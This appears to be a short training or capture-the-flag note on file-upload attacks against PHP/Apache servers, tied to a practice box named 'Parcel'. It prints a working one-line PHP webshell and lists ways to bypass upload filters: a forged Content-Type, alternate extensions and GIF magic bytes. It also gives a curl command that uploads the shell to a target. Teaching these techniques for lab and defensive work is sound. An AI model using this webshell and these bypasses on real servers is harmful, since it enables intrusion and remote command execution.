# File-upload attacks

## The goal
Upload a file that the server will later **execute** as code. On a PHP/Apache box that means
getting a `.php` (or `.phtml`, `.pht`) file into a web-reachable directory, then visiting it.

```php
<?php echo shell_exec($_GET['c']); ?>
```

Visiting `http://TARGET/uploads/shell.phtml?c=id` then runs `id` as the web user.

## Common weak checks and how they fail
- **Trusting the `Content-Type` header.** The client sends it, so you can lie. Send your script with `Content-Type: image/png`.
- **Blocking only `.php`.** Apache often also executes `.phtml`, `.pht`, `.php5`. Blocking one extension is not enough.
- **Checking only the extension, not content.** A real image with a `.php` name can still execute.
- **Magic-byte checks.** Prepend `GIF89a;` so the file "looks" like a GIF but still runs as PHP.

## Workflow
1. Upload a normal image. Learn the rules (where it lands, what is rejected).
2. Find which rule is weak.
3. Upload your webshell bending that rule.
4. Browse to it and run commands.

`curl` lets you forge both the name and the type:

```
curl -F 'photo=@shell.phtml;type=image/png' http://TARGET/
```

**Parcel** is the box for this.
